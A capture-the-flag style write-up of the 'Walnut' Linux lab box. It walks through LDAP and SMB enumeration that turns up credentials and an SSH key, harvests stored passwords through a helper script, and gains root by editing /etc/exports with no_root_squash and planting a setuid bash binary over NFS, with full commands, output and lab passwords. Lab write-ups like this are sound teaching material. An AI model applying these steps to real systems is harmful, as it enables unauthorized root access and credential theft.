---
description: a cool linux boot to root box
cover: ../.gitbook/assets/walnut-cover.png
coverY: 0
layout:
  width: default
  cover:
    visible: true
    size: full
    mask: radial
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
tags:
  - smb
  - bash
  - nfs
  - ldap
---

# Walnut

{% embed url="https://www.hacksmarter.org/courses/966a53e1-2045-42c5-9724-0efbe438172e/" %}

## Objective

You have been assigned a penetration test on a critical Linux server in the client's environment. The primary objective is to gain root-level access to this system to demonstrate maximum impact from the engagement.

## Initial Access

The client has provided you with credentials for an "Assumed Breach" scenario.

```
username: larryburns
password: IloveMontgommery!
Host: walnut.local
```

## Enumeration

### Rustscan

```
└─# rustscan -a 10.1.1.121 -- -sC -sV -Pn -oA Nmap/
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
I scanned ports so fast, even my computer was surprised.

[~] The config file is expected to be at "/root/.rustscan.toml"
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
[!] Your file limit is very small, which negatively impacts RustScan's speed. Use the Docker image, or up the Ulimit with '--ulimit 5000'.
Open 10.1.1.121:22
Open 10.1.1.121:111
Open 10.1.1.121:139
Open 10.1.1.121:389
Open 10.1.1.121:445
Open 10.1.1.121:2049
Open 10.1.1.121:35025
Open 10.1.1.121:38305
Open 10.1.1.121:44143
Open 10.1.1.121:51831
Open 10.1.1.121:57407
[~] Starting Script(s)
[>] Running script "nmap -vvv -p {{port}} -{{ipversion}} {{ip}} -sC -sV -Pn -oA Nmap/" on ip 10.1.1.121
Depending on the complexity of the script, results may take some time to appear.
[~] Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-04 21:32 +0530
NSE: Loaded 158 scripts for scanning.
NSE: Script Pre-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 21:32
Completed NSE at 21:32, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 21:32
Completed NSE at 21:32, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 21:32
Completed NSE at 21:32, 0.00s elapsed
mass_dns: Using DNS server 127.0.2.2
mass_dns: Using DNS server 127.0.2.3
Initiating Parallel DNS resolution of 1 host. at 21:32
Completed Parallel DNS resolution of 1 host. at 21:32, 0.00s elapsed
Initiating SYN Stealth Scan at 21:32
Scanning WALNUT.local (10.1.1.121) [11 ports]
Discovered open port 44143/tcp on 10.1.1.121
Discovered open port 139/tcp on 10.1.1.121
Discovered open port 35025/tcp on 10.1.1.121
Discovered open port 51831/tcp on 10.1.1.121
Discovered open port 22/tcp on 10.1.1.121
Discovered open port 2049/tcp on 10.1.1.121
Discovered open port 57407/tcp on 10.1.1.121
Discovered open port 111/tcp on 10.1.1.121
Discovered open port 38305/tcp on 10.1.1.121
Discovered open port 445/tcp on 10.1.1.121
Discovered open port 389/tcp on 10.1.1.121
Completed SYN Stealth Scan at 21:32, 0.58s elapsed (11 total ports)
Initiating Service scan at 21:32
Scanning 11 services on WALNUT.local (10.1.1.121)
Completed Service scan at 21:33, 11.70s elapsed (11 services on 1 host)
NSE: Script scanning 10.1.1.121.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 21:33
Completed NSE at 21:33, 6.16s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 21:33
Completed NSE at 21:33, 2.86s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 21:33
Completed NSE at 21:33, 0.00s elapsed
Nmap scan report for WALNUT.local (10.1.1.121)
Host is up, received user-set (0.32s latency).
Scanned at 2026-12-04 21:32:58 IST for 22s

PORT      STATE SERVICE     REASON         VERSION
22/tcp    open  ssh         syn-ack ttl 62 OpenSSH 9.6p1 Ubuntu 3ubuntu13.18 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 a1:50:1d:04:de:66:51:74:29:2d:8e:87:af:5d:7d:17 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBDAe2OGwLE70VoJDOkmnOr88x5SbEbR7mN7xhBqklK0Eyhcd9Edl4BwWaZmZ04fp2XG5bcRYfVYvD6LCxNDXSQk=
|   256 4a:db:47:8c:fa:61:66:2e:22:e5:df:da:bb:b3:ce:c5 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIIrrcUB1RZkqREz6oXnJ6JoTHvvkQfCehxAricf5Lelq
111/tcp   open  rpcbind     syn-ack ttl 62 2-4 (RPC #100000)
| rpcinfo:
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  3,4          111/tcp6  rpcbind
|   100000  3,4          111/udp6  rpcbind
|   100003  3,4         2049/tcp   nfs
|   100003  3,4         2049/tcp6  nfs
|   100005  1,2,3      37064/udp   mountd
|   100005  1,2,3      38305/tcp   mountd
|   100005  1,2,3      42353/tcp6  mountd
|   100005  1,2,3      44780/udp6  mountd
|   100021  1,3,4      35025/tcp   nlockmgr
|   100021  1,3,4      40877/tcp6  nlockmgr
|   100021  1,3,4      47131/udp   nlockmgr
|   100021  1,3,4      55303/udp6  nlockmgr
|   100227  3           2049/tcp   nfs_acl
|_  100227  3           2049/tcp6  nfs_acl
139/tcp   open  netbios-ssn syn-ack ttl 62 Samba smbd 4
389/tcp   open  ldap        syn-ack ttl 62 OpenLDAP 2.2.X - 2.3.X
445/tcp   open  netbios-ssn syn-ack ttl 62 Samba smbd 4
2049/tcp  open  nfs_acl     syn-ack ttl 62 3 (RPC #100227)
35025/tcp open  nlockmgr    syn-ack ttl 62 1-4 (RPC #100021)
38305/tcp open  mountd      syn-ack ttl 62 1-3 (RPC #100005)
44143/tcp open  status      syn-ack ttl 62 1 (RPC #100024)
51831/tcp open  mountd      syn-ack ttl 62 1-3 (RPC #100005)
57407/tcp open  mountd      syn-ack ttl 62 1-3 (RPC #100005)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Host script results:
| p2p-conficker:
|   Checking for Conficker.C or higher...
|   Check 1 (port 57542/tcp): CLEAN (Couldn't establish connection (ERROR))
|   Check 2 (port 55664/tcp): CLEAN (Couldn't establish connection (ERROR))
|   Check 3 (port 64823/udp): CLEAN (Couldn't receive bytes: ERROR)
|   Check 4 (port 65215/udp): CLEAN (Couldn't receive bytes: ERROR)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled but not required
| nbstat: NetBIOS name: WALNUT, NetBIOS user: <unknown>, NetBIOS MAC: <unknown> (unknown)
| Names:
|   WALNUT<00>           Flags: <unique><active>
|   WALNUT<03>           Flags: <unique><active>
|   WALNUT<20>           Flags: <unique><active>
|   \x01\x02__MSBROWSE__\x02<01>  Flags: <group><active>
|   WORKGROUP<00>        Flags: <group><active>
|   WORKGROUP<1d>        Flags: <unique><active>
|   WORKGROUP<1e>        Flags: <group><active>
| Statistics:
|   00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
|   00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
|_  00 00 00 00 00 00 00 00 00 00 00 00 00 00
| smb2-time:
|   date: 2026-12-04T16:03:11
|_  start_date: N/A
|_clock-skew: -1s
```

* First let’s the generate the hosts file

```
nxc smb 10.1.1.121 --generate-hosts-file hosts.txt
```

```
└─# nxc smb 10.1.1.121 --generate-hosts-file hosts.txt
SMB         10.1.1.121      445    WALNUT           [*] Unix - Samba (name:WALNUT) (domain:local) (signing:True) (SMBv1:None) (Null Auth:True)
└─# cat hosts.txt
10.1.1.121     WALNUT.local WALNUT
```

Services : `SSH , SMB , NFS , LDAP`

### SMB

```
smbclient -L //10.1.1.121 -U 'larryburns%IloveMontgommery'
```

```
└─# smbclient -L //10.1.1.121 -U 'larryburns%IloveMontgommery'

	Sharename       Type      Comment
	---------       ----      -------
	print$          Disk      Printer Drivers
	automation      Disk      automation share
	IPC$            IPC       IPC Service (walnut server (Samba, Ubuntu))
Reconnecting with SMB1 for workgroup listing.
smbXcli_negprot_smb1_done: No compatible protocol selected by server.
Protocol negotiation to server 10.1.1.121 (for a protocol between LANMAN1 and NT1) failed: NT_STATUS_INVALID_NETWORK_RESPONSE
Unable to connect with SMB1 -- no workgroup available

```

* `smbclient` was able to list shares where as `nxc` was not able to

```
└─# nxc smb walnut -u larryburns -p 'IloveMontgommery!' --shares
```

```
└─# nxc smb walnut -u larryburns -p 'IloveMontgommery!' --shares
SMB         10.1.1.121      445    WALNUT           [*] Unix - Samba (name:WALNUT) (domain:local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.1.121      445    WALNUT           [+] local\larryburns:IloveMontgommery! (Guest)
SMB         10.1.1.121      445    WALNUT           [-] Error enumerating shares: STATUS_ACCESS_DENIED
```

* I tried to connect to the only interesting share i see which is `automation`

```
smbclient //10.1.1.121/automation -U 'larryburns%IloveMontgommery!'
```

```
└─# smbclient //10.1.1.121/automation -U 'larryburns%IloveMontgommery!'
tree connect failed: NT_STATUS_ACCESS_DENIED
```

### SSH

```
ssh larryburns@walnut
```

```
└─# ssh larryburns@walnut
larryburns@walnut's password:
Permission denied, please try again.
```

* No ssh access!

### Ldap

> Note that this is `openldap` not `microsoft ldap` which is used in `Active Directory` both has different syntax

```
ldapsearch -x -H ldap://10.1.1.121 -D "uid=larryburns,ou=people,dc=walnut,dc=local" -w 'IloveMontgommery!' -b "dc=walnut,dc=local"
```

```
└─# ldapsearch -x -H ldap://10.1.1.121 -D "uid=larryburns,ou=people,dc=walnut,dc=local" -w 'IloveMontgommery!' -b "dc=walnut,dc=local"
# extended LDIF
#
# LDAPv3
# base <dc=walnut,dc=local> with scope subtree
# filter: (objectclass=*)
# requesting: ALL
#

# walnut.local
dn: dc=walnut,dc=local
objectClass: top
objectClass: dcObject
objectClass: organization
o: Kurumi inc
dc: walnut

# Groups, walnut.local
dn: ou=Groups,dc=walnut,dc=local
objectClass: organizationalUnit
ou: Groups

# People, walnut.local
dn: ou=People,dc=walnut,dc=local
objectClass: organizationalUnit
ou: People

# automation, Groups, walnut.local
dn: cn=automation,ou=Groups,dc=walnut,dc=local
objectClass: posixGroup
cn: miners
cn: automation
gidNumber: 7789
memberUid: automation

# briangeoff, Groups, walnut.local
dn: cn=briangeoff,ou=Groups,dc=walnut,dc=local
objectClass: posixGroup
cn: miners
cn: briangeoff
gidNumber: 1000
memberUid: briangeoff

# larryburns, Groups, walnut.local
dn: cn=larryburns,ou=Groups,dc=walnut,dc=local
objectClass: posixGroup
cn: miners
cn: larryburns
gidNumber: 1001
memberUid: larryburns

# automation, People, walnut.local
dn: uid=automation,ou=People,dc=walnut,dc=local
objectClass: inetOrgPerson
objectClass: posixAccount
objectClass: shadowAccount
uid: automation
sn: automation
givenName: automation
cn: automation
displayName: automation
uidNumber: 7789
gidNumber: 7789
gecos: automation
loginShell: /bin/bash
homeDirectory: /home/automation
description: old pw <REDACTED> please change pw on all servers

# briangeoff, People, walnut.local
dn: uid=briangeoff,ou=People,dc=walnut,dc=local
objectClass: inetOrgPerson
objectClass: posixAccount
objectClass: shadowAccount
uid: briangeoff
sn: Geoff
givenName: Brian
cn: briangeoff
displayName: briangeoff
uidNumber: 1000
gidNumber: 1000
gecos: Brian Geoff
loginShell: /bin/bash
homeDirectory: /home/briangeoff

# larryburns, People, walnut.local
dn: uid=larryburns,ou=People,dc=walnut,dc=local
objectClass: inetOrgPerson
objectClass: posixAccount
objectClass: shadowAccount
uid: larryburns
sn: Burns
givenName: Larry
cn: larryburns
displayName: larryburns
uidNumber: 1001
gidNumber: 1001
gecos: Larry Burns
loginShell: /bin/bash
homeDirectory: /home/larryburns
userPassword:: e1NTSEF9amdUN0V4SEtocDVDQm92clBaYzhMYkJiNXVwK1JNcUI=

# search result
search: 2
result: 0 Success

# numResponses: 10
# numEntries: 9
```

* Here we find two Credentials

```
automation:<REDACTED>
larryburns:e1NTSEF9amdUN0V4SEtocDVDQm92clBaYzhMYkJiNXVwK1JNcUI
```

* But we already have creds for larryburns , anyway it looks like base64 encoded

```
echo "e1NTSEF9amdUN0V4SEtocDVDQm92clBaYzhMYkJiNXVwK1JNcUI=" | base64 -d
```

```
└─# echo "e1NTSEF9amdUN0V4SEtocDVDQm92clBaYzhMYkJiNXVwK1JNcUI=" | base64 -d
{SSHA}jgT7ExHKhp5CBovrPZc8LbBb5up+RMqB
```

* I tried to crack the hash

```
hashcat -m 111 hash.txt /usr/share/wordlists/rockyou.txt
```

```
└─# hashcat -m 111 hash.txt /usr/share/wordlists/rockyou.txt
hashcat (v8.0.0) starting

nvmlDeviceGetFanSpeed(): Not Supported

CUDA API (CUDA 13.2)
====================
* Device #01: NVIDIA GeForce RTX 5060 Laptop GPU, 7011/7702 MB, 26MCU

OpenCL API (OpenCL 3.0 CUDA 13.2.88) - Platform #1 [NVIDIA Corporation]
=======================================================================
* Device #02: NVIDIA GeForce RTX 5060 Laptop GPU, skipped

OpenCL API (OpenCL 3.0 PoCL 7.1+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 21.1.8, SLEEF, DISTRO, POCL_DEBUG) - Platform #2 [The pocl project]
====================================================================================================================================================
* Device #03: cpu-skylake-avx512-AMD Ryzen 9 8940HX with Radeon Graphics, skipped

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 256
Minimum salt length supported by kernel: 0
Maximum salt length supported by kernel: 256

Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344392
* Bytes.....: 139921507

Hashes: 1 digests; 1 unique digests, 1 unique salts
Bitmaps: 13 bits, 8192 entries, 0x00001fff mask, 32768 bytes
Rules: 1

Optimizers applied:
* Zero-Byte
* Early-Skip
* Not-Iterated
* Single-Hash
* Single-Salt
* Raw-Hash

ATTENTION! Pure (unoptimized) backend kernels selected.
Pure kernels can crack longer passwords, but drastically reduce performance.
If you want to switch to optimized kernels, append -O to your commandline.
See the above message to find out about the exact limits.

Watchdog: Temperature abort trigger set to 90c

Host memory allocated for this attack: 1404 MB (8283 MB free)

Approaching final keyspace - workload adjusted.

Session..........: hashcat
Status...........: Exhausted
Hash.Mode........: 111 (nsldaps, SSHA-1(Base64), Netscape LDAP SSHA)
Hash.Target......: {SSHA}jgT7ExHKhp5CBovrPZc8LbBb5up+RMqB
Time.Started.....: Sat Dec  5 14:39:03 2026 (1 sec)
Time.Estimated...: Sat Dec  5 14:39:04 2026 (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-256 bytes)
Guess.Base.......: Feed (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........: 43465.6 kH/s (1.73ms) @ Accel:1020 Loops:1 Thr:64 Vec:1
Recovered........: 0/1 (0.00%) Digests (total), 0/1 (0.00%) Digests (new)
Progress.........: 14344392/14344392 (100.00%)
Rejected.........: 7/14344392 (0.01%)
Restore.Point....: 14344392/14344392 (100.00%)
Restore.Sub......: #01:0/0
Candidate.Engine.: Host Generator + PCIe
Candidates.#01...: 09075775519 -> $HEX[042a0337c2a156616d6f732103]
Hardware.Mon.#01.: Temp: 43c Util:  0% Core:1545MHz Mem:12001MHz Bus:8

Started: Sat Dec  5 14:38:57 2026
Stopped: Sat Dec  5 14:39:04 2026

```

* But i was not able to , since we already know the password i didn't waste any more time to crack it

### NFS

```
└─# showmount -e 10.1.1.121
Export list for 10.1.1.121:
```

* NFS shows nothing

## Access as automation

* We use the credentials found from `ldap` to enumerate
* I tried to use those creds for ssh but ssh only accepts key based auth

```
ssh automation@walnut
```

```
└─# ssh automation@walnut
automation@walnut: Permission denied (publickey).
```

* Now i tested the creds on `SMB`

```
nxc smb walnut.local -u automation -p '<REDACTED>' --shares
```

```
└─# nxc smb walnut.local -u automation -p '<REDACTED>' --shares
SMB         10.1.1.121      445    WALNUT           [*] Unix - Samba (name:WALNUT) (domain:local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.1.121      445    WALNUT           [+] local\automation:asdh023incasdahff9
SMB         10.1.1.121      445    WALNUT           [*] Enumerated shares
SMB         10.1.1.121      445    WALNUT           Share           Permissions     Remark
SMB         10.1.1.121      445    WALNUT           -----           -----------     ------
SMB         10.1.1.121      445    WALNUT           print$          READ            Printer Drivers
SMB         10.1.1.121      445    WALNUT           automation      READ,WRITE      automation share
SMB         10.1.1.121      445    WALNUT           IPC$                            IPC Service (walnut server (Samba, Ubuntu))
```

* We see that we have read,write access on the share `automation`

```
smbclient //10.1.1.121/automation -U automation
```

```
└─# smbclient //10.1.1.121/automation -U automation
Password for [WORKGROUP\automation]:
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Sat Dec  5 14:42:22 2026
  ..                                  D        0  Sat Dec  5 14:42:22 2026
  .bash_history                       H     1006  Fri Dec  4 20:10:58 2026
  scripts                             D        0  Fri Sep 19 01:58:59 2025
  .ssh                               DH        0  Fri Sep 19 19:09:26 2025
  .hidden                            DH        0  Fri Sep 19 00:52:44 2025
  .cache                             DH        0  Thu Sep 18 19:08:52 2025
  .lesshst                            H       20  Fri Sep 19 00:54:25 2025
  user.txt                            N       33  Sun Aug 30 18:23:47 2026
  .gnupg                             DH        0  Fri Dec  4 19:44:08 2026
  .viminfo                            H    11817  Fri Sep 19 01:58:59 2025

		8408452 blocks of size 1024. 2680676 blocks available
smb: \> get .ssh\id_rsa
getting file \.ssh\id_rsa of size 2610 as .ssh\id_rsa (2.4 KiloBytes/sec) (average 2.4 KiloBytes/sec)
smb: \> exit
```

* After connecting to the share `automation` we see that it is the home folder of the user `automation`
* I grabbed the user’s `id_rsa` to connect via `SSH`

#### user.txt

* First fix the permissions over the `id_rsa` file

```
└─# chmod 600 id_rsa
```

```
└─# ls -l id_rsa
-rw------- 1 root root 2610 Dec  4 19:39 id_rsa
```

```
└─# ssh automation@walnut -i id_rsa
Welcome to Ubuntu 24.04.4 LTS (GNU/Linux 6.8.0-138-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/pro
Failed to connect to https://changelogs.ubuntu.com/meta-release-lts. Check your Internet connection or proxy settings

Last login: Fri Dec  4 14:09:57 2026 from 10.0.0.247
automation@walnut:~$ ls
scripts  user.txt
automation@walnut:~$ cat user.txt
<REDACTED>
```

* We are able to `SSH` in and grab the `user.txt`
* We also see that we have a folder called `scripts` we `cd` into the folder and see what it contains

```
automation@walnut:~$ cd scripts/
automation@walnut:~/scripts$ ls
logs  runScript.sh
```

* We see what the `runScript.sh` file contains

```bash
#!/bin/bash

PARM1="$1"
PARM2=`echo -n "$1" | md5sum | cut -d' ' -f 1`
PARM3="$2"
DATE=`date +%d.%m.%Y-%Hh%m.%S`

su - "$PARM1" -c "$PARM3" < /home/automation/.hidden/"$PARM2" > /home/automation/scripts/logs/"$1"-"$DATE".log
```

* So what this script does is , It takes two arguments from the user 1st is `the user you want to run the 2nd argument as` the 2nd argument takes a `cmd` to be run
* But the script also finds the md5 hash of the first argument which is `username` and pipes the input of the contents of the file `/home/automation/.hidden/md5(username)` and spits the output in `/home/automation/scripts/logs/username-date`
* So when there is no `tty` to type password into , the file `/home/automation/.hidden/md5(username)` has the password of the user and the `su` cmd takes the password from that file
* So now i try to find the user’s in the system

```bash
automation@walnut:~/scripts$ cat /etc/passwd | cut -d ':' -f 1
root
daemon
bin
sys
sync
games
man
lp
mail
news
uucp
proxy
www-data
backup
list
irc
_apt
nobody
systemd-network
systemd-timesync
dhcpcd
messagebus
systemd-resolve
pollinate
polkitd
usbmux
sshd
openldap
_rpc
statd
automation
syslog
uuidd
tcpdump
localjob1
localjob2
localjob3
localjob4
```

* So the user’s we need to focus on is

```bash
localjob1
localjob2
localjob3
localjob4
```

* Now find the md5 hashes of those 4 user’s and find the contents of that respective md5hash file in `/home/automation/.hidden` and get credentials for the 4 user’s

```
automation@walnut:~/.hidden$ echo -n 'localjob1' | md5sum | cut -d ' ' -f 1
4f378611beed879f4f62a43ac18452a9
automation@walnut:~/.hidden$ echo -n 'localjob2' | md5sum | cut -d ' ' -f 1
af5f60ab1fe78c4a34e37c9cb4cc58b8
automation@walnut:~/.hidden$ echo -n 'localjob3' | md5sum | cut -d ' ' -f 1
b4d2ab0ea77f3306355ac7b2bcfcd614
automation@walnut:~/.hidden$ echo -n 'localjob4' | md5sum | cut -d ' ' -f 1
b410af005ed0c033fd5e89720fdf2d57
```

```
localjob1:brYfZknjTirtrPgM8V65
localjob2:cKvFZVPbrxEqCkCLPM70
localjob3:<REDACTED>
localjob4:Q8NPUgCvuBQ636tzFBh3
```

* For the user `localjob3` he’s original file is empty in `/home/automation/.hidden` but he has `backup` file
* I have `su` into all the 4 user’s and tried `sudo -l` and found this with user `localjob3`

```
automation@walnut:~/scripts$ su localjob3
Password:
localjob3@walnut:/home/automation/scripts$ sudo -l
Matching Defaults entries for localjob3 on walnut:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User localjob3 may run the following commands on walnut:
    (ALL) NOPASSWD: /usr/bin/systemctl restart nfs-kernel-server.service
```

* We can able to restart the `nfs server` with `sudo` with `no password` which will make the service run as `root`
* If we edit the `/etc/exports` file we can gain root access to the system

```
localjob3@walnut:/home/automation/scripts$ nano /etc/exports
localjob3@walnut:/home/automation/scripts$ cat /etc/exports
# /etc/exports: the access control list for filesystems which may be exported
#		to NFS clients.  See exports(5).
#
# Example for NFSv2 and NFSv3:
# /srv/homes       hostname1(rw,sync,no_subtree_check) hostname2(ro,sync,no_subtree_check)
#
# Example for NFSv4:
# /srv/nfs4        gss/krb5i(rw,sync,fsid=0,crossmnt,no_subtree_check)
# /srv/nfs4/homes  gss/krb5i(rw,sync,no_subtree_check)
#
/ *(rw,sync,no_root_squash)
```

* I have added entry of the directory `/`
* I can do two things either get `root.txt` and end the `machine` or for fun get `get root shell`
* First let’s restart the service

```
localjob3@walnut:/home/automation/scripts$ sudo /usr/bin/systemctl restart nfs-kernel-server.service
```

* Now let’s run `showmount` to find the available shares

```
showmount -e 10.1.1.121
```

```
└─# showmount -e 10.1.1.121
Export list for 10.1.1.121:
/ *
```

* Now we mount the share to our `attacker’s system`

```
└─# mkdir /tmp/walnut

└─# mount -t nfs 10.1.1.121:/ /tmp/walnut
```

#### root.txt

* We get our `root.txt`

```
└─# cd /tmp/walnut

└─# cd root

└─# ls
root.txt

└─# cat root.txt
<REDACTED>
```

## Access as root

* See that we have added the option `no_root_squash` to the share `/` on `NFS` on the `target system`
* This option let’s us to create `root` files created on `attacker’s system` to be trusted and shows the file owner as `root` on the `target system`
* We create `.c` file with the code

```c
#include <stdlib.h>
#include <unistd.h>

int main() {
    setuid(0);
    setgid(0);
    system("/bin/bash -p");
    return 0;
}
```

* We now compile it

```c
gcc pwn.c -o pwn
```

* We add `suid` bit to the file `pwn`

```
 chmod 4755 pwn
```

* We copy this file to `/home/automation` using `NFS` on the `target system`
* We run the file `pwn`

```
localjob3@walnut:/home/automation$./pwn
root@walnut:/home/automation#
```

* Now we have `root` shell
* One more method is to add our `public key` to `authorized_keys` of `root`

<figure><img src="../.gitbook/assets/image (18).png" alt=""><figcaption></figcaption></figure>
